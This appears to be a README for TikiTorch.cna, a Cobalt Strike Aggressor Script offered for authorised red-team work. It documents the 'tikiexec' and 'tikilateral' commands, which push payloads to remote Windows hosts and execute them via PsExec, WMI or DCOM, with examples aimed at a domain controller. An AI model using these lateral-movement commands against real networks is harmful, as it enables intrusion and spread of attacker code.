`TikiTorch.cna` provides an Aggressor Script and Template files for Cobalt Strike.

## TikiExec
`tikiexec` automates lateral movement using PsExec.

### Usage
```
beacon> help tikiexec
Copy a TikiTorch payload to the remote target
and execute it using the Service Control Manager.

Use: tikiexec [target] [listener] [x64|x86] [binary]
```

![](https://github.com/rasta-mouse/TikiTorch/wiki/images/aggressor/tikiexec.png)

## TikiLateral
`tikilateral` automates lateral movement using multiple payloads and remote code execution techniques

### Usage
```
beacon> help tikilateral
Execute a TikiTorch payload on the remote target using
the specified payload type and code execution method.

Use: tikilateral [target] [listener] [x64|x86] [binary] [payload] [method]

     Payloads: powershell
               msbuild

     Methods: wmi:processcallcreate
              dcom:mmc20.application
              dcom:shellwindows
              dcom:shellbrowserwindow
              dcom:exceldde

Example: tikilateral dc1 smb x64 c:\windows\system32\svchost.exe msbuild dcom:mmc20.application
Example: tikilateral dc1 smb x64 c:\windows\notepad.exe powershell wmi:processcallcreate
```

![](https://github.com/rasta-mouse/TikiTorch/wiki/images/aggressor/tikilateral.png)

## MiscTools
[MiscTools](https://github.com/rasta-mouse/MiscTools) are required to execute the commands on the target systems.